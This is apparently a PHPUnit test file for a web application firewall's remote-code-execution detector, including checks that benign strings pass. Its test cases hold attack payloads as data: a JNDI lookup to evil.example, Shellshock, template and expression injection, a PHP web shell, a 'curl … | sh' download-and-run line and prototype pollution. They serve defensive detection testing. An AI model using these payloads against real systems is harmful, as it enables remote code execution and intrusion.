<?php

use AIWAF\Core\RcePolicy;
use AIWAF\Core\SqlInjectionPolicy;
use PHPUnit\Framework\TestCase;

require_once __DIR__ . '/../vendor/autoload.php';

class TestRcePolicy extends TestCase
{
    public function testDetectsRceFamiliesAndEncodedPayloads(): void
    {
        $cases = [
            'rce_jndi_lookup' => '${${lower:j}${::-n}di:rmi://evil.example/a}',
            'rce_shellshock' => "() { :; }; /bin/bash -c 'id'",
            'rce_serialized_object' => 'O:8:"Exploit":1:{s:3:"cmd";s:2:"id";}',
            'rce_expression' => "T(java.lang.Runtime).getRuntime().exec('id')",
            'rce_template_escape' => "{{ lipsum.__globals__['os'].popen('id').read() }}",
            'rce_shell_payload' => 'curl http://evil.example/x.sh | sh',
            'rce_php' => "<?php system(\$_GET['c']); ?>",
            'rce_script_upload' => 'filename="shell.php"',
            'rce_prototype_pollution' => '{"__proto__":{"isAdmin":true}}',
        ];
        foreach ($cases as $rule => $value) $this->assertSame($rule, RcePolicy::classify($value), $rule);
        $this->assertSame('rce_jndi_lookup', RcePolicy::classify('JHtqbmRpOmxkYXA6Ly9ldmlsLmV4YW1wbGUvYX0='));
    }

    public function testOrdinaryValuesAreAllowed(): void
    {
        foreach (['${HOME}/projects', 'what is __proto__ in javascript', 'name; id',
                  'the `id` field', '{"constructor":"Acme Builders","prototype":true}',
                  'filename="beach.jpg"'] as $value) {
            $this->assertNull(RcePolicy::classify($value), $value);
        }
    }

    public function testRequestInspectionChecksStructuredInputAndSkippedSqlHeaders(): void
    {
        $this->assertSame('rce_jndi_lookup', SqlInjectionPolicy::inspect([
            'HTTP_ACCEPT' => '${jndi:ldap://evil.example/a}',
        ], [], [], '/', 65536));
        $this->assertSame('rce_prototype_pollution', SqlInjectionPolicy::inspect([], [], [], '/', 65536,
            '{"user":{"__proto__":{"admin":true}}}'));
        $this->assertSame('rce_serialized_object', SqlInjectionPolicy::inspect([
            'QUERY_STRING' => 'user=bob&data=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA',
        ], [], [], '/', 65536));
    }
}
